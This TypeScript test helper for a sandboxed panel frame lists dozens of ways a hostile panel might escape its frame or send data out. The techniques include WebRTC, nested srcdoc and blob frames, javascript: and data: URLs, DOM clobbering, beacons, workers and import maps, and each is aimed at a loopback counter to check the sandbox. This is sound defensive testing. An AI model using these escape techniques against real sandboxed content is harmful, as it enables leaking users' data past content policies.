// A hostile panel (S2 15.6): the ways out of its frame that the page suite knows, as code a panel
// runs, and the counters on loopback that say what one reached. Used with the bare frame
// (panel-fence.test.ts) and through skydeck's own host of it (panels.test.ts).
import { createSocket } from 'node:dgram';
import { readFileSync } from 'node:fs';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import type { TestContext } from 'node:test';

const BOOT = readFileSync(new URL('../../web/panel-frame.js', import.meta.url), 'utf8');

/** Posts to the page what the panel saw. */
export const REPORT = "const report = (r) => parent.postMessage({ type: 'report', r }, '*');";

/** Counters on loopback: what a frame reached. */
export interface Sink {
  http: string;
  /** STUN over UDP and TURN over TCP, as `iceServers`. */
  ice: string;
  reached(): Reached;
}

export interface Reached {
  http: string[];
  tcp: number;
  udp: number;
}

export async function sink(t: TestContext): Promise<Sink> {
  const requests: string[] = [];
  let tcp = 0;
  let udp = 0;
  const server = createServer((req, res) => {
    requests.push(req.url ?? '');
    res.writeHead(200, { 'Content-Type': 'text/javascript', 'Access-Control-Allow-Origin': '*' });
    res.end('');
  });
  server.on('connection', () => tcp++);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const stun = createSocket('udp4');
  stun.on('message', () => udp++);
  await new Promise<void>((resolve) => stun.bind(0, '127.0.0.1', resolve));
  t.after(() => {
    server.closeAllConnections();
    server.close();
    stun.close();
  });
  const port = (server.address() as AddressInfo).port;
  return {
    http: `http://127.0.0.1:${port}`,
    ice: JSON.stringify([
      { urls: `stun:127.0.0.1:${stun.address().port}` },
      { urls: `turn:127.0.0.1:${port}?transport=tcp`, username: 'u', credential: 'c' },
    ]),
    reached: () => ({ http: [...requests], tcp, udp }),
  };
}

/** WebRTC towards the sink. */
const rtc = (ice: string): string =>
  `const c = new RTCPeerConnection({ iceServers: ${ice} }); c.createDataChannel('x');` +
  'c.createOffer().then((o) => c.setLocalDescription(o));';

/** A closing script tag inside a script of the panel's. */
const END = '<\\/script>';
/** `code` in a script tag, as a JavaScript string for the panel's script. */
const inTag = (code: string): string => `'<script>' + ${JSON.stringify(code)} + '${END}'`;
const nested = (srcdoc: string): string =>
  `const f = document.createElement('iframe'); f.srcdoc = ${srcdoc}; document.body.append(f);`;
const blobOf = (code: string): string =>
  `const u = URL.createObjectURL(new Blob([${JSON.stringify(code)}], { type: 'text/javascript' }));`;
/** The boot script itself in a nested frame, which is what the first policy lets run there. */
const nestedBoot = (before: string, inner: string): string =>
  `const boot = ${JSON.stringify(BOOT)};
   addEventListener('message', (e) => {
     if (e.data?.type === 'boot' && e.source === frames[0]) {
       frames[0].postMessage({ type: 'load', html: ${inTag(inner)} }, '*');
     }
     if (e.data?.type === 'inner') report('inner ' + e.data.r);
   });
   ${nested(`'${before}<script>' + boot + '${END}'`)}`;

/** Every way out: the code a panel runs, given the sink's address and ICE servers. */
export const WAYS_OUT: Readonly<Record<string, (http: string, ice: string) => string>> = {
  'WebRTC itself': (_, ice) => rtc(ice),
  'WebRTC in a srcdoc frame': (_, ice) => nested(inTag(rtc(ice))),
  'the same in a closed shadow root': (_, ice) =>
    `const h = document.createElement('div'); document.body.append(h);
     const f = document.createElement('iframe'); f.srcdoc = ${inTag(rtc(ice))};
     h.attachShadow({ mode: 'closed' }).append(f);`,
  'WebRTC in a handler of a srcdoc frame': (_, ice) =>
    nested(`'<img src=x onerror=\\'' + ${JSON.stringify(rtc(ice).replaceAll("'", '`'))} + '\\'>'`),
  'WebRTC in a blob: script of a srcdoc frame': (_, ice) =>
    blobOf(rtc(ice)) + nested(`'<script src="' + u + '">${END}'`),
  'WebRTC in a blob: module of a srcdoc frame': (_, ice) =>
    blobOf(rtc(ice)) +
    nested(`'<script type=module src="' + u + '">${END}<link rel=modulepreload href="' + u + '">'`),
  'WebRTC under the boot script in a srcdoc frame': (_, ice) =>
    nestedBoot(
      '',
      `parent.postMessage({ type: 'inner', r: typeof RTCPeerConnection }, '*'); ${rtc(ice)}`,
    ),
  'the same with names that hide the boot script’s own': (_, ice) =>
    nestedBoot('<iframe name=RTCPeerConnection></iframe><form name=performance></form>', rtc(ice)),
  'WebRTC of an empty frame': (_, ice) =>
    `const f = document.createElement('iframe'); document.body.append(f);
     const RTCPeerConnection = f.contentWindow.RTCPeerConnection; ${rtc(ice)}`,
  'WebRTC in a javascript: frame': (_, ice) =>
    `const f = document.createElement('iframe');
     f.src = 'javascript:' + encodeURIComponent(${JSON.stringify(rtc(ice))});
     document.body.append(f);`,
  'a javascript: address of its own': (_, ice) =>
    `location = 'javascript:' + encodeURIComponent(${JSON.stringify(rtc(ice))});`,
  'a data: address of its own': (_, ice) =>
    `location = 'data:text/html,' + encodeURIComponent(${inTag(rtc(ice))});`,
  'a data: object': (_, ice) =>
    `const f = document.createElement('object');
     f.data = 'data:text/html,' + encodeURIComponent(${inTag(rtc(ice))}); document.body.append(f);`,
  'its own reload': () => 'location.reload();',
  'an address of its own': (http) => `location = '${http}/self';`,
  'an address for the whole window': (http) => `top.location = '${http}/top';`,
  'a window of its own': (http) => `window.open('${http}/popup');`,
  'a click on a link, with a ping': (http) =>
    `for (const target of ['_self', '_blank', '_top']) {
       const a = document.createElement('a'); a.href = '${http}/a'; a.ping = '${http}/ping';
       a.target = target; document.body.append(a); a.click();
     }`,
  'a refresh in a meta tag': (http) =>
    `document.head.innerHTML = '<meta http-equiv=refresh content="0;url=${http}/meta">';`,
  'a form': (http) =>
    `const f = document.createElement('form'); f.action = '${http}/form';
     document.body.append(f); f.submit();`,
  fetch: (http) => `fetch('${http}/fetch', { mode: 'no-cors' });`,
  XMLHttpRequest: (http) =>
    `const x = new XMLHttpRequest(); x.open('GET', '${http}/xhr'); x.send();`,
  sendBeacon: (http) => `navigator.sendBeacon('${http}/beacon', 'x');`,
  EventSource: (http) => `new EventSource('${http}/events');`,
  WebSocket: (http) => `new WebSocket('${http.replace('http', 'ws')}/ws');`,
  WebTransport: (http) => `new WebTransport('${http.replace('http:', 'https:')}/');`,
  'a script from outside': (http) =>
    `const s = document.createElement('script'); s.src = '${http}/s.js?secret'; document.head.append(s);`,
  'a module from outside': (http) => `import('${http}/m.js?secret');`,
  'an import in a blob: module': (http) =>
    `const s = document.createElement('script'); s.type = 'module';
     s.src = URL.createObjectURL(new Blob(['import "${http}/static.js"'], { type: 'text/javascript' }));
     document.head.append(s);`,
  'an import map': (http) =>
    `const s = document.createElement('script'); s.type = 'importmap';
     s.textContent = '{"imports":{"x":"${http}/map.js"}}'; document.head.append(s); import('x');`,
  'speculation rules': (http) =>
    `const s = document.createElement('script'); s.type = 'speculationrules';
     s.textContent = JSON.stringify({ prefetch: [{ source: 'list', urls: ['${http}/spec'], eagerness: 'immediate' }] });
     document.head.append(s);`,
  'a worker': (http) => `new Worker(URL.createObjectURL(new Blob(['fetch("${http}/worker")'])));`,
  'an image': (http) => `new Image().src = '${http}/image';`,
  'links in the head': (http) =>
    `for (const rel of ['prefetch', 'preload', 'modulepreload', 'stylesheet', 'icon', 'manifest', 'preconnect']) {
       const l = document.createElement('link'); l.rel = rel; if (rel === 'preload') l.as = 'script';
       l.href = '${http}/' + rel; document.head.append(l);
     }`,
  'pictures and styles': (http) =>
    `document.body.innerHTML = '<video src="${http}/v"></video><svg><use href="${http}/u.svg#x"/>' +
       '<image href="${http}/i.png"/></svg><embed src="${http}/e"><style>@import "${http}/imp.css";' +
       '@font-face{font-family:z;src:url(${http}/f.woff)}body{font-family:z;background:url(${http}/bg)}</style>';`,
  'a srcdoc frame that asks outside': (http) =>
    nested(
      `'<script src="${http}/n.js">${END}<img src="${http}/n.png"><link rel=prefetch href="${http}/np">'`,
    ),
  'a frame from outside': (http) =>
    `const f = document.createElement('iframe'); f.src = '${http}/frame'; document.body.append(f);`,
};

/** A page that says that it runs, then tries `code`: one that leaves could take its word along. */
export const trying = (code: string): string =>
  `<title>T</title><body>panel<script>${REPORT} report('runs');
   setTimeout(() => { try { ${code} report('ran'); } catch (e) { report('threw ' + e.name); } }, 100);</script>`;

/** The same asked by markup alone, without a script. */
export const MARKUP = (http: string, ice: string): string =>
  `<!doctype html><head><base href="${http}/"><meta http-equiv="refresh" content="1;url=${http}/meta">
   <link rel="stylesheet" href="${http}/css"><link rel="preload" as="image" href="${http}/pre">
   <script src="${http}/s.js"></script></head>
   <body background="${http}/body"><img src="${http}/i.png" srcset="${http}/i2.png 2x">
   <iframe src="${http}/frame"></iframe><object data="${http}/object"></object>
   <iframe srcdoc="<script>${rtc(ice).replaceAll('"', '&quot;')}</script>"></iframe>
   <noscript><img src="${http}/noscript"></noscript>
   <script>${REPORT} report('ran');</script>`;
